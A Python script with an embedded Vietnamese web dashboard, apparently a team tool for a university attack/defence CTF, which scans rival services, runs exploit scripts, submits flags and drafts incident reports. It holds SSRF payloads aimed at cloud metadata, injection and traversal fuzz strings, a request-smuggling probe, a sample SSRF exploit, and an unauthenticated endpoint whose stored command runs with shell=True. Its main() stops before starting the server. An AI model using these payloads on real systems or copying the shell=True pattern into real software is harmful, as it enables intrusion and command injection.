#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
RedlineOps 2026 - Công cụ hỗ trợ WannaGame A/D REDLINE 2026
- 100% offline, Python stdlib, KHÔNG AI/LLM
- Không tấn công hạ tầng giảng viên, không DoS/flood
- Chỉ tương tác: service 7 đội (10.60.N.10), local recovery 127.0.0.1:8090,
  scoreboard (GET read-only), submission TCP 10.201.0.1:6666
"""

import os, sys, json, re, time, socket, threading, subprocess, glob, html
from http.server import ThreadingHTTPServer, BaseHTTPRequestHandler
from urllib.request import Request, urlopen
from urllib.error import URLError, HTTPError
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor, as_completed

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CONFIG_PATH = os.path.join(BASE_DIR, "config.json")
EVIDENCE_DIR = os.path.join(BASE_DIR, "evidence")
EXPLOIT_DIR = os.path.join(BASE_DIR, "exploits")
os.makedirs(EVIDENCE_DIR, exist_ok=True)
os.makedirs(EXPLOIT_DIR, exist_ok=True)

FLAG_RE = re.compile(r"W1\{[^}\r\n]+\}")
LOCK = threading.Lock()

DEFAULT_CONFIG = {
    "team_id": 1,
    "vpn_ip": "10.202.0.1",
    "teams": [{"id": i, "ip": f"10.60.{i:02d}.10"} for i in range(1, 8)],
    "services": [
        {"name": "Gateway", "type": "http", "port": 9200, "health_path": "/health", "e2e_path": "/e2e", "offense": False},
        {"name": "Ember",   "type": "tcp",  "port": 7070, "offense": True},
        {"name": "Depot",   "type": "tcp",  "port": 9003, "offense": True},
        {"name": "Vault",   "type": "tcp",  "port": 61551, "offense": True}
    ],
    "orchestrator": {"host": "127.0.0.1", "port": 8090},
    "submission": {"host": "10.201.0.1", "port": 6666, "delay_sec": 0.6},
    "scoreboard_url": "http://10.201.0.1:18083/competition/scoreboard/",
    "competition": {
        "recovery_start": "08:00",
        "recovery_free_end": "08:45",
        "recovery_end": "09:00",
        "total_ad_ticks": 16
    },
    "recovery_checker_cmd": "python3 checker.py --once --base http://127.0.0.1:8090",
    "max_workers": 6
}

def load_config():
    if not os.path.exists(CONFIG_PATH):
        with open(CONFIG_PATH, "w", encoding="utf-8") as f:
            json.dump(DEFAULT_CONFIG, f, indent=2, ensure_ascii=False)
        return DEFAULT_CONFIG
    with open(CONFIG_PATH, encoding="utf-8") as f:
        return json.load(f)

def save_config(cfg):
    with open(CONFIG_PATH, "w", encoding="utf-8") as f:
        json.dump(cfg, f, indent=2, ensure_ascii=False)

# ---------------- STATE ----------------
STATE = {
    "health": {},
    "recovery": {"health": None, "e2e": None, "checker_out": "", "recognized": False, "ts": None},
    "flags": {},
    "submissions": [],
    "exploit_log": [],
    "fuzz_log": [],
    "scoreboard_text": "",
    "report": {"timeline": "", "root_cause": {"Gateway": "", "Ember": "", "Depot": "", "Vault": ""},
               "actions": "", "lessons": ""}
}

# ---------------- NETWORK HELPERS ----------------
def http_get(url, timeout=3):
    req = Request(url, headers={"User-Agent": "RedlineOps/2026"})
    with urlopen(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", errors="replace")

def tcp_probe(host, port, timeout=3):
    with socket.create_connection((host, port), timeout=timeout):
        return True

def check_one_service(ip, svc):
    try:
        if svc["type"] == "http":
            st, body = http_get(f"http://{ip}:{svc['port']}{svc.get('health_path','/health')}")
            ok = (st == 200 and ("OK" in body or "ok" in body.lower()))
            return {"status": "up" if ok else "faulty", "detail": f"HTTP {st} {body[:120]}", "ts": time.time()}
        else:
            tcp_probe(ip, svc["port"])
            return {"status": "up", "detail": "TCP connected", "ts": time.time()}
    except Exception as e:
        return {"status": "down", "detail": str(e)[:160], "ts": time.time()}

def run_health_scan(cfg):
    tasks = []
    with ThreadPoolExecutor(max_workers=cfg.get("max_workers", 6)) as ex:
        for t in cfg["teams"]:
            for svc in cfg["services"]:
                tasks.append((t["id"], svc["name"], ex.submit(check_one_service, t["ip"], svc)))
        for tid, sname, fut in tasks:
            key = f"{tid}|{sname}"
            with LOCK:
                STATE["health"][key] = fut.result()

def check_local_recovery(cfg):
    orch = cfg["orchestrator"]
    base = f"http://{orch['host']}:{orch['port']}"
    res = {"health": None, "e2e": None, "ts": time.time()}
    try:
        st, body = http_get(base + "/health")
        res["health"] = {"http": st, "body": body[:2000]}
    except Exception as e:
        res["health"] = {"error": str(e)}
    try:
        st, body = http_get(base + "/e2e")
        res["e2e"] = {"http": st, "body": body[:2000]}
    except Exception as e:
        res["e2e"] = {"error": str(e)}
    cmd = cfg.get("recovery_checker_cmd", "")
    if cmd:
        try:
            p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30, cwd=BASE_DIR)
            out = (p.stdout or "") + "\n" + (p.stderr or "")
            res["checker_out"] = out[-4000:]
            res["recognized"] = ("RECOGNIZED=YES" in out)
        except Exception as e:
            res["checker_out"] = f"checker error: {e}"
    with LOCK:
        STATE["recovery"] = res
    return res

def submit_single_flag(flag, cfg):
    sub = cfg["submission"]
    try:
        with socket.create_connection((sub["host"], sub["port"]), timeout=5) as s:
            s.sendall((flag.strip() + "\n").encode())
            resp = s.recv(1024).decode("utf-8", errors="replace").strip()
            return resp or "NO_RESPONSE"
    except Exception as e:
        return f"ERR({e})"

def run_exploit_script(script_path, target_ip, port, timeout=20):
    ext = os.path.splitext(script_path)[1].lower()
    if ext == ".py":
        cmd = [sys.executable, script_path, target_ip, str(port)]
    else:
        cmd = ["bash", script_path, target_ip, str(port)]
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout, cwd=BASE_DIR)
        out = (p.stdout or "") + "\n" + (p.stderr or "")
        flags = FLAG_RE.findall(out)
        return {"ok": True, "flags": flags, "out": out[-2000:]}
    except subprocess.TimeoutExpired:
        return {"ok": False, "flags": [], "out": "TIMEOUT"}
    except Exception as e:
        return {"ok": False, "flags": [], "out": str(e)}

# ---------------- RECOVERY SCORE FORMULA ----------------
def recovery_score_estimate(cfg, now=None):
    comp = cfg["competition"]
    now = now or datetime.now()
    def hm(s):
        h, m = map(int, s.split(":"))
        return now.replace(hour=h, minute=m, second=0, microsecond=0)
    t0 = hm(comp["recovery_start"])
    t_free = hm(comp["recovery_free_end"])
    t_end = hm(comp["recovery_end"])
    if now <= t_free:
        return 10000, "Trong 45 phút đầu (+10,000)"
    if now < t_end:
        n = (now - t_free).total_seconds() / 60.0
        n = min(15.0, max(0.0, n))
        score = max(2500, 10000 * (1 - 0.75 * n / 15.0))
        return int(score), f"Chậm {n:.1f} phút sau mốc 45'"
    return 0, "Quá 09:00 (0 điểm)"

# ---------------- HTML FRONTEND (embedded, offline) ----------------
INDEX_HTML = r"""<!DOCTYPE html>
<html lang="vi">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>RedlineOps 2026</title>
<style>
:root{--bg:#0b1020;--panel:#121a2e;--panel2:#0f1628;--line:#23304d;--txt:#e6edf7;--muted:#8fa3c0;
--ok:#22c55e;--warn:#f59e0b;--bad:#ef4444;--info:#38bdf8;--accent:#7c3aed;}
*{box-sizing:border-box} body{margin:0;font-family:ui-monospace,Consolas,monospace;background:var(--bg);color:var(--txt);font-size:13px}
header{display:flex;align-items:center;justify-content:space-between;padding:10px 16px;background:linear-gradient(90deg,#111a33,#0b1020);border-bottom:1px solid var(--line)}
header h1{font-size:16px;margin:0;letter-spacing:1px} .badge{padding:3px 8px;border-radius:999px;font-size:11px;border:1px solid var(--line)}
.tabs{display:flex;gap:4px;padding:8px 12px;background:var(--panel2);border-bottom:1px solid var(--line);flex-wrap:wrap}
.tab{padding:7px 12px;border-radius:8px;cursor:pointer;border:1px solid transparent;color:var(--muted)}
.tab.active{background:var(--panel);color:var(--txt);border-color:var(--accent)}
main{padding:14px;max-width:1500px;margin:0 auto}
.grid{display:grid;gap:12px}.g2{grid-template-columns:1fr 1fr}.g3{grid-template-columns:repeat(3,1fr)}
.card{background:var(--panel);border:1px solid var(--line);border-radius:10px;padding:12px;overflow:auto}
.card h3{margin:0 0 8px;font-size:13px;color:var(--info);text-transform:uppercase;letter-spacing:.5px}
button{background:#1b2743;color:var(--txt);border:1px solid var(--line);padding:7px 12px;border-radius:8px;cursor:pointer;font-family:inherit;font-size:12px}
button:hover{border-color:var(--info)} button.primary{background:var(--accent);border-color:var(--accent)}
button.danger{background:#4c1d1d;border-color:#7f1d1d} button.ok{background:#14351f;border-color:#166534}
input,textarea,select{background:#0d1425;color:var(--txt);border:1px solid var(--line);border-radius:7px;padding:6px 8px;font-family:inherit;font-size:12px;width:100%}
textarea{min-height:70px} label{display:block;color:var(--muted);font-size:11px;margin:6px 0 2px}
table{width:100%;border-collapse:collapse;font-size:12px} th,td{border-bottom:1px solid var(--line);padding:5px 6px;text-align:left}
th{color:var(--muted);font-weight:600} .up{color:var(--ok)} .down{color:var(--bad)} .warn{color:var(--warn)}
pre{background:#080d1a;border:1px solid var(--line);border-radius:8px;padding:8px;white-space:pre-wrap;max-height:260px;overflow:auto;font-size:11px}
.toast{position:fixed;right:14px;bottom:14px;background:#111a33;border:1px solid var(--info);padding:10px 14px;border-radius:8px;display:none;z-index:99}
.kpi{font-size:22px;font-weight:bold} .muted{color:var(--muted)}
.row{display:flex;gap:8px;align-items:center;flex-wrap:wrap}
.banner{padding:8px 12px;border-radius:8px;background:#2a1a0a;border:1px solid #7c4a03;color:#fcd34d;margin-bottom:10px}
</style>
</head>
<body>
<header>
  <h1>🛡️ REDLINEOPS 2026 <span class="muted">| A/D Supply Chain</span></h1>
  <div class="row">
    <span class="badge" id="clock">--:--:--</span>
    <span class="badge">Team <b id="teamId">1</b> · VPN <b id="vpnIp">10.202.0.1</b></span>
    <button onclick="loadAll()">↻ Refresh</button>
  </div>
</header>

<div class="tabs">
  <div class="tab active" data-t="overview" onclick="switchTab(this)">Tổng quan &amp; Tuân thủ</div>
  <div class="tab" data-t="recovery" onclick="switchTab(this)">Recovery</div>
  <div class="tab" data-t="sla" onclick="switchTab(this)">SLA &amp; Recon</div>
  <div class="tab" data-t="attack" onclick="switchTab(this)">Tấn công &amp; Nộp Flag</div>
  <div class="tab" data-t="fuzz" onclick="switchTab(this)">Fuzzer Lab</div>
  <div class="tab" data-t="report" onclick="switchTab(this)">Báo cáo ứng cứu</div>
</div>

<main>
<div class="banner">⚠️ Quy tắc bắt buộc: KHÔNG dùng AI/LLM/chatbot · KHÔNG DoS/flood/spam · KHÔNG phá hoại service đội khác (chỉ thu thập flag) · KHÔNG tấn công hạ tầng giảng viên/scoreboard/submission · KHÔNG chặn IP/thay đổi routing.</div>

<section id="tab-overview">
  <div class="grid g3">
    <div class="card"><h3>Điểm khôi phục ước tính</h3><div class="kpi" id="recScore">--</div><div class="muted" id="recNote"></div></div>
    <div class="card"><h3>ATK hiện tại (ước tính)</h3><div class="kpi" id="atkCount">0 / 288</div><div class="muted">6 đối thủ × 3 service × 16 tick</div></div>
    <div class="card"><h3>Service đội mình</h3><div id="ownHealth" class="muted">Chưa quét</div></div>
  </div>
  <div class="grid g2" style="margin-top:12px">
    <div class="card"><h3>Scoreboard (GET read-only)</h3>
      <div class="row"><button onclick="fetchScoreboard()">Tải scoreboard</button></div>
      <pre id="scoreboardBox">Chưa tải</pre>
    </div>
    <div class="card"><h3>Cấu hình nhanh</h3>
      <label>Team ID</label><input id="cfgTeamId" type="number">
      <label>VPN IP</label><input id="cfgVpn">
      <label>Submission delay (giây)</label><input id="cfgDelay" type="number" step="0.1">
      <label>Recovery checker command</label><input id="cfgChecker">
      <div class="row" style="margin-top:8px"><button class="primary" onclick="saveCfg()">Lưu cấu hình</button></div>
    </div>
  </div>
</section>

<section id="tab-recovery" style="display:none">
  <div class="grid g2">
    <div class="card"><h3>Kiểm tra cụm local (127.0.0.1:8090)</h3>
      <div class="row"><button class="primary" onclick="runRecovery()">Chạy /health + /e2e + checker</button></div>
      <div id="recStatus" style="margin-top:8px"></div>
      <pre id="recOut">Chưa chạy</pre>
    </div>
    <div class="card"><h3>Minh chứng &amp; nộp Giảng viên</h3>
      <label>Recovery flag (từ reverse redline.bin)</label><input id="recFlag" placeholder="W1{...}">
      <div class="row" style="margin-top:8px">
        <button onclick="exportEvidence()">Xuất minh chứng JSON</button>
        <button onclick="copyEvidence()">Copy log RECOGNIZED</button>
      </div>
      <pre id="evidencePreview">Chưa xuất</pre>
      <div class="muted">Điều kiện công nhận: 4 node up qua /health và /e2e trả HTTP 200, overall: OK, đủ 4/4 bước, manifest order/ref/lot/stage. Nộp trước 09:00 theo giờ máy chủ nhận.</div>
    </div>
  </div>
</section>

<section id="tab-sla" style="display:none">
  <div class="card">
    <div class="row"><button class="primary" onclick="runHealth()">Quét 7 đội × 4 node</button>
      <span class="muted">SLA: UP = √7 ≈ 2.6458 · recovering ≈ 1.3229 · down/faulty/timeout = 0</span></div>
    <div id="slaSummary" style="margin:8px 0"></div>
    <div id="healthMatrix">Chưa quét</div>
  </div>
</section>

<section id="tab-attack" style="display:none">
  <div class="grid g2">
    <div class="card"><h3>Chạy Exploit (thư mục exploits/)</h3>
      <div class="muted">Script nhận argv[1]=target_ip, argv[2]=port; in flag W1{...} ra stdout.</div>
      <div class="row" style="margin:8px 0">
        <button onclick="listExploits()">Liệt kê script</button>
        <button class="primary" onclick="runExploits()">Chạy tất cả (có giới hạn)</button>
      </div>
      <pre id="exploitList">Chưa liệt kê</pre>
      <pre id="exploitOut">Chưa chạy</pre>
    </div>
    <div class="card"><h3>Flag Pool &amp; Nộp TCP 10.201.0.1:6666</h3>
      <label>Thêm flag thủ công (mỗi dòng 1 flag)</label>
      <textarea id="manualFlags" placeholder="W1{...}"></textarea>
      <div class="row" style="margin-top:8px">
        <button onclick="addManualFlags()">Thêm vào pool</button>
        <button class="primary" onclick="submitPool()">Nộp toàn bộ pool (có throttle)</button>
        <button class="danger" onclick="clearPool()">Xoá pool</button>
      </div>
      <pre id="flagPool">Pool trống</pre>
      <pre id="subLog">Chưa nộp</pre>
    </div>
  </div>
</section>

<section id="tab-fuzz" style="display:none">
  <div class="grid g2">
    <div class="card"><h3>Fuzzer HTTP an toàn (rate-limit)</h3>
      <label>URL đích (ví dụ http://10.60.2.10:9200/)</label><input id="fuzzUrl">
      <label>Method</label><select id="fuzzMethod"><option>GET</option><option>POST</option></select>
      <label>Payloads (mỗi dòng 1 payload)</label>
      <textarea id="fuzzPayloads">'
"
../
%00
${7*7}
{{7*7}}
http://169.254.169.254/latest/meta-data/
http://127.0.0.1:8090/health</textarea>
      <div class="row" style="margin-top:8px"><button class="primary" onclick="runFuzz()">Chạy fuzz (tối đa 30 payload, delay 0.3s)</button></div>
      <pre id="fuzzOut">Chưa chạy</pre>
    </div>
    <div class="card"><h3>Gợi ý theo hint: IMDS / SSRF / Parser Differential / Double Free</h3>
      <ul class="muted">
        <li><b>SSRF/IMDS:</b> thử tham số URL trỏ tới <code>http://169.254.169.254/</code>, <code>http://127.0.0.1:8090/e2e</code>, <code>http://localhost:8090/health</code>.</li>
        <li><b>Parser Differential:</b> gửi cặp request khác nhau về <code>Content-Length</code> vs <code>Transfer-Encoding: chunked</code>, URL encoding, Unicode normalization; so sánh response.</li>
        <li><b>Double Free:</b> dùng script riêng (pwntools) trong <code>exploits/</code>, chạy 1 lần mỗi target — không lặp gây DoS.</li>
        <li><b>IDMS/IMDS:</b> kiểm tra endpoint nội bộ, header đặc biệt, đường dẫn metadata.</li>
      </ul>
      <pre id="diffOut">Chưa chạy parser differential</pre>
      <button onclick="runParserDiff()">Chạy Parser Differential mẫu</button>
    </div>
  </div>
</section>

<section id="tab-report" style="display:none">
  <div class="card">
    <h3>Báo cáo ứng cứu sự cố (2 điểm học phần)</h3>
    <label>Timeline (0.5)</label><textarea id="repTimeline"></textarea>
    <div class="grid g2">
      <div><label>Root-cause Gateway (0.5)</label><textarea id="repGw"></textarea></div>
      <div><label>Root-cause Ember</label><textarea id="repEmber"></textarea></div>
      <div><label>Root-cause Depot</label><textarea id="repDepot"></textarea></div>
      <div><label>Root-cause Vault</label><textarea id="repVault"></textarea></div>
    </div>
    <label>Hành động + bằng chứng (0.5)</label><textarea id="repActions"></textarea>
    <label>Bài học (0.5)</label><textarea id="repLessons"></textarea>
    <div class="row" style="margin-top:8px">
      <button class="primary" onclick="saveReport()">Lưu báo cáo</button>
      <button onclick="exportReport()">Xuất Markdown</button>
    </div>
    <pre id="reportOut">Chưa xuất</pre>
  </div>
</section>
</main>

<div class="toast" id="toast"></div>

<script>
let CFG = null, STATE = null;

function toast(msg){const t=document.getElementById('toast');t.textContent=msg;t.style.display='block';setTimeout(()=>t.style.display='none',2500);}
function switchTab(el){document.querySelectorAll('.tab').forEach(x=>x.classList.remove('active'));el.classList.add('active');
  ['overview','recovery','sla','attack','fuzz','report'].forEach(k=>{
    document.getElementById('tab-'+k).style.display = (k===el.dataset.t)?'block':'none';});}
function esc(s){return (s||'').replace(/[&<>]/g,c=>({'&':'&amp;','<':'&lt;','>':'&gt;'}[c]));}

async function api(path, body){
  const opt = body? {method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify(body)} : {};
  const r = await fetch(path, opt); return await r.json();
}

async function loadAll(){
  const d = await api('/api/state');
  CFG = d.config; STATE = d.state;
  document.getElementById('teamId').textContent = CFG.team_id;
  document.getElementById('vpnIp').textContent = CFG.vpn_ip;
  document.getElementById('cfgTeamId').value = CFG.team_id;
  document.getElementById('cfgVpn').value = CFG.vpn_ip;
  document.getElementById('cfgDelay').value = CFG.submission.delay_sec;
  document.getElementById('cfgChecker').value = CFG.recovery_checker_cmd||'';
  document.getElementById('recScore').textContent = d.recovery_score.score;
  document.getElementById('recNote').textContent = d.recovery_score.note;
  document.getElementById('atkCount').textContent = d.atk_count + ' / 288';
  renderOwnHealth(); renderPool(); renderSubLog(); renderRecovery(); renderHealthMatrix();
}
setInterval(()=>{const n=new Date();document.getElementById('clock').textContent=n.toLocaleTimeString();},1000);
setInterval(loadAll, 15000);

function renderOwnHealth(){
  const div=document.getElementById('ownHealth'); const tid=CFG.team_id;
  let h='<table><tr><th>Service</th><th>Status</th><th>Detail</th></tr>';
  CFG.services.forEach(s=>{
    const k=tid+'|'+s.name; const v=STATE.health[k]||{status:'unknown',detail:''};
    h+=`<tr><td>${s.name}:${s.port}</td><td class="${v.status==='up'?'up':'down'}">${v.status}</td><td class="muted">${esc(v.detail)}</td></tr>`;
  });
  h+='</table>'; div.innerHTML=h;
}

async function runHealth(){ toast('Đang quét...'); await api('/api/health/scan',{}); await loadAll(); toast('Quét xong'); }
function renderHealthMatrix(){
  const div=document.getElementById('healthMatrix');
  let h='<table><tr><th>Team</th>';
  CFG.services.forEach(s=>h+=`<th>${s.name}</th>`); h+='</tr>';
  CFG.teams.forEach(t=>{
    h+=`<tr><td>${t.id} (${t.ip})</td>`;
    CFG.services.forEach(s=>{
      const v=STATE.health[t.id+'|'+s.name]||{status:'-',detail:''};
      h+=`<td class="${v.status==='up'?'up':(v.status==='-'?'muted':'down')}" title="${esc(v.detail)}">${v.status}</td>`;
    }); h+='</tr>';
  });
  h+='</table>'; div.innerHTML=h;
  const cnt=Object.values(STATE.health).filter(v=>v.status==='up').length;
  document.getElementById('slaSummary').innerHTML = `<span class="muted">UP services: <b>${cnt}</b> / ${CFG.teams.length*CFG.services.length} · SLA tick ước tính: <b>${(cnt*2.6458).toFixed(2)}</b></span>`;
}

async function runRecovery(){ toast('Đang kiểm tra local...'); const d=await api('/api/recovery/check',{}); STATE.recovery=d.recovery; renderRecovery(); toast('Xong'); }
function renderRecovery(){
  const r=STATE.recovery||{}; const box=document.getElementById('recStatus');
  if(!r.ts){box.innerHTML='<span class="muted">Chưa kiểm tra</span>';return;}
  let h='';
  h+=`<div>Health: ${r.health&&r.health.http===200?'<span class="up">200 OK</span>':'<span class="down">Lỗi</span>'} · `;
  h+=`e2e: ${r.e2e&&r.e2e.http===200?'<span class="up">200 OK</span>':'<span class="down">Lỗi</span>'} · `;
  h+=`RECOGNIZED: ${r.recognized?'<span class="up">YES</span>':'<span class="warn">NO</span>'}</div>`;
  box.innerHTML=h;
  document.getElementById('recOut').textContent = (JSON.stringify({health:r.health,e2e:r.e2e,checker:r.checker_out},null,2)).slice(0,4000);
}
function exportEvidence(){
  const flag=document.getElementById('recFlag').value.trim();
  const payload={flag, recovery:STATE.recovery, ts:new Date().toISOString()};
  document.getElementById('evidencePreview').textContent = JSON.stringify(payload,null,2);
  api('/api/evidence/export', payload); toast('Đã lưu vào evidence/');
}
function copyEvidence(){ navigator.clipboard.writeText(STATE.recovery.checker_out||''); toast('Đã copy checker log'); }

async function listExploits(){ const d=await api('/api/exploits/list'); document.getElementById('exploitList').textContent = d.files.join('\n')||'(trống)'; }
async function runExploits(){ toast('Đang chạy exploit...'); const d=await api('/api/exploits/run',{}); document.getElementById('exploitOut').textContent=JSON.stringify(d.result,null,2); await loadAll(); toast('Exploit xong'); }

function renderPool(){
  const keys=Object.keys(STATE.flags||{});
  document.getElementById('flagPool').textContent = keys.length? keys.join('\n') : 'Pool trống';
}
function renderSubLog(){
  const arr=(STATE.submissions||[]).slice(-50).map(x=>`[${new Date(x.ts*1000).toLocaleTimeString()}] ${x.flag} -> ${x.resp}`);
  document.getElementById('subLog').textContent = arr.join('\n')||'Chưa nộp';
}
function addManualFlags(){
  const lines=document.getElementById('manualFlags').value.split(/\s+/).filter(Boolean);
  api('/api/flags/add',{flags:lines}).then(loadAll); toast('Đã thêm '+lines.length+' flag');
}
async function submitPool(){
  toast('Đang nộp (throttle)...');
  const d=await api('/api/flags/submit',{});
  document.getElementById('subLog').textContent = JSON.stringify(d.results,null,2);
  await loadAll(); toast('Nộp xong');
}
async function clearPool(){ await api('/api/flags/clear',{}); loadAll(); }

async function runFuzz(){
  const url=document.getElementById('fuzzUrl').value.trim();
  const method=document.getElementById('fuzzMethod').value;
  const payloads=document.getElementById('fuzzPayloads').value.split('\n').filter(Boolean).slice(0,30);
  const d=await api('/api/fuzz/http',{url,method,payloads});
  document.getElementById('fuzzOut').textContent=JSON.stringify(d.results,null,2);
}
async function runParserDiff(){
  const url=document.getElementById('fuzzUrl').value.trim();
  const d=await api('/api/fuzz/diff',{url});
  document.getElementById('diffOut').textContent=JSON.stringify(d.results,null,2);
}

function saveReport(){
  const body={timeline:repTimeline.value, root_cause:{Gateway:repGw.value,Ember:repEmber.value,Depot:repDepot.value,Vault:repVault.value},
    actions:repActions.value, lessons:repLessons.value};
  api('/api/report/save',body).then(()=>toast('Đã lưu báo cáo'));
}
async function exportReport(){
  const d=await api('/api/report/export',{});
  document.getElementById('reportOut').textContent=d.markdown;
  toast('Đã xuất Markdown vào evidence/');
}
async function saveCfg(){
  await api('/api/config',{team_id:Number(cfgTeamId.value),vpn_ip:cfgVpn.value,delay:Number(cfgDelay.value),checker:cfgChecker.value});
  toast('Đã lưu cấu hình'); loadAll();
}
async function fetchScoreboard(){ const d=await api('/api/scoreboard',{}); document.getElementById('scoreboardBox').textContent=d.text||d.error||'Không có dữ liệu'; }
loadAll();
</script>
</body>
</html>
"""

# ---------------- API HANDLERS ----------------
class Handler(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        pass

    def _send(self, code, body, ctype="application/json"):
        data = body.encode("utf-8") if isinstance(body, str) else body
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _json(self, obj, code=200):
        self._send(code, json.dumps(obj, ensure_ascii=False))

    def do_GET(self):
        if self.path == "/" or self.path.startswith("/?"):
            return self._send(200, INDEX_HTML, "text/html; charset=utf-8")
        if self.path == "/api/state":
            cfg = load_config()
            rec_score, rec_note = recovery_score_estimate(cfg)
            atk_count = len([f for f, v in STATE["flags"].items() if v.get("status") == "OK"])
            return self._json({
                "config": cfg,
                "state": STATE,
                "recovery_score": {"score": rec_score, "note": rec_note},
                "atk_count": atk_count
            })
        if self.path == "/api/exploits/list":
            files = sorted([os.path.basename(p) for p in glob.glob(os.path.join(EXPLOIT_DIR, "*"))
                            if p.endswith((".py", ".sh"))])
            return self._json({"files": files})
        self._json({"error": "not found"}, 404)

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length) if length else b"{}"
        try:
            data = json.loads(raw.decode("utf-8"))
        except Exception:
            data = {}
        cfg = load_config()

        if self.path == "/api/config":
            cfg["team_id"] = int(data.get("team_id", cfg["team_id"]))
            cfg["vpn_ip"] = data.get("vpn_ip", cfg["vpn_ip"])
            cfg["submission"]["delay_sec"] = float(data.get("delay", cfg["submission"]["delay_sec"]))
            cfg["recovery_checker_cmd"] = data.get("checker", cfg["recovery_checker_cmd"])
            save_config(cfg)
            return self._json({"ok": True})

        if self.path == "/api/health/scan":
            run_health_scan(cfg)
            return self._json({"ok": True})

        if self.path == "/api/recovery/check":
            res = check_local_recovery(cfg)
            return self._json({"recovery": res})

        if self.path == "/api/evidence/export":
            fn = os.path.join(EVIDENCE_DIR, f"recovery_evidence_{int(time.time())}.json")
            with open(fn, "w", encoding="utf-8") as f:
                json.dump(data, f, indent=2, ensure_ascii=False)
            return self._json({"ok": True, "file": fn})

        if self.path == "/api/exploits/run":
            files = sorted([p for p in glob.glob(os.path.join(EXPLOIT_DIR, "*")) if p.endswith((".py", ".sh"))])
            result = []
            targets = [(t, s) for t in cfg["teams"] if t["id"] != cfg["team_id"] for s in cfg["services"] if s.get("offense")]
            for fp in files:
                for t, s in targets[:6]:
                    r = run_exploit_script(fp, t["ip"], s["port"])
                    result.append({"script": os.path.basename(fp), "target": f"{t['ip']}:{s['port']}", "flags": r["flags"], "ok": r["ok"], "out": r["out"][:300]})
                    for fl in r["flags"]:
                        with LOCK:
                            STATE["flags"].setdefault(fl, {"source": f"{t['id']}:{s['name']}", "ts": time.time(), "status": "PENDING"})
            STATE["exploit_log"].extend(result)
            return self._json({"result": result})

        if self.path == "/api/flags/add":
            for fl in data.get("flags", []):
                fl = fl.strip()
                if FLAG_RE.fullmatch(fl):
                    with LOCK:
                        STATE["flags"].setdefault(fl, {"source": "manual", "ts": time.time(), "status": "PENDING"})
            return self._json({"ok": True})

        if self.path == "/api/flags/clear":
            with LOCK:
                STATE["flags"].clear()
            return self._json({"ok": True})

        if self.path == "/api/flags/submit":
            results = []
            delay = cfg["submission"].get("delay_sec", 0.6)
            to_submit = list(STATE["flags"].keys())
            for fl in to_submit:
                if STATE["flags"][fl].get("status") in ("OK", "OWN", "DUP"):
                    continue
                resp = submit_single_flag(fl, cfg)
                rec = {"flag": fl, "resp": resp, "ts": time.time()}
                results.append(rec)
                with LOCK:
                    STATE["submissions"].append(rec)
                    STATE["flags"][fl]["status"] = "OK" if resp.upper().startswith("OK") else resp
                time.sleep(delay)
            return self._json({"results": results})

        if self.path == "/api/fuzz/http":
            url = data.get("url", "").strip()
            method = data.get("method", "GET")
            payloads = data.get("payloads", [])[:30]
            results = []
            for p in payloads:
                try:
                    if method == "GET":
                        sep = "&" if "?" in url else "?"
                        st, body = http_get(url + sep + "q=" + p, timeout=3)
                    else:
                        req = Request(url, data=("q=" + p).encode(), method="POST")
                        with urlopen(req, timeout=3) as r:
                            st, body = r.status, r.read().decode("utf-8", errors="replace")
                    results.append({"payload": p, "status": st, "body": body[:250]})
                except Exception as e:
                    results.append({"payload": p, "error": str(e)[:200]})
                time.sleep(0.3)
            STATE["fuzz_log"].extend(results)
            return self._json({"results": results})

        if self.path == "/api/fuzz/diff":
            url = data.get("url", "").strip()
            results = []
            variants = [
                ("CL", {"Content-Length": "0"}),
                ("TE", {"Transfer-Encoding": "chunked"}),
                ("Encoded", {"X-Test": "%2e%2e%2f"}),
            ]
            for name, hdr in variants:
                try:
                    req = Request(url, headers=hdr)
                    with urlopen(req, timeout=3) as r:
                        results.append({"variant": name, "status": r.status, "body": r.read().decode("utf-8", errors="replace")[:200]})
                except Exception as e:
                    results.append({"variant": name, "error": str(e)[:200]})
                time.sleep(0.3)
            return self._json({"results": results})

        if self.path == "/api/scoreboard":
            try:
                st, txt = http_get(cfg["scoreboard_url"], timeout=5)
                STATE["scoreboard_text"] = txt[:5000]
                return self._json({"text": txt[:5000]})
            except Exception as e:
                return self._json({"error": str(e)})

        if self.path == "/api/report/save":
            STATE["report"] = {
                "timeline": data.get("timeline", ""),
                "root_cause": data.get("root_cause", {}),
                "actions": data.get("actions", ""),
                "lessons": data.get("lessons", "")
            }
            return self._json({"ok": True})

        if self.path == "/api/report/export":
            r = STATE["report"]
            md = f"""# Báo cáo ứng cứu sự cố – WannaGame Redline 2026

## 1. Timeline
{r.get('timeline','')}

## 2. Root-cause theo node
- **Gateway**: {r.get('root_cause',{}).get('Gateway','')}
- **Ember**: {r.get('root_cause',{}).get('Ember','')}
- **Depot**: {r.get('root_cause',{}).get('Depot','')}
- **Vault**: {r.get('root_cause',{}).get('Vault','')}

## 3. Hành động + bằng chứng
{r.get('actions','')}

## 4. Bài học
{r.get('lessons','')}
"""
            fn = os.path.join(EVIDENCE_DIR, f"incident_report_{int(time.time())}.md")
            with open(fn, "w", encoding="utf-8") as f:
                f.write(md)
            return self._json({"markdown": md, "file": fn})

        self._json({"error": "not found"}, 404)

def main():
    sample = os.path.join(EXPLOIT_DIR, "example_ssrf.py")
    if not os.path.exists(sample):
        with open(sample, "w", encoding="utf-8") as f:
            f.write('''#!/usr/bin/env python3
import sys, urllib.request, re
ip, port = sys.argv[1], sys.argv[2]
try:
    r = urllib.request.urlopen(f"http://{ip}:{port}/?url=http://169.254.169.254/latest/meta-data/", timeout=5)
    body = r.read().decode("utf-8", "replace")
    for m in re.findall(r"W1\\{[^}]+\\}", body):
        print(m)
except Exception as e:
    print("ERR", e, file=sys.stderr)
''')
    port = int(os.environ.get("PORT", "8888"))
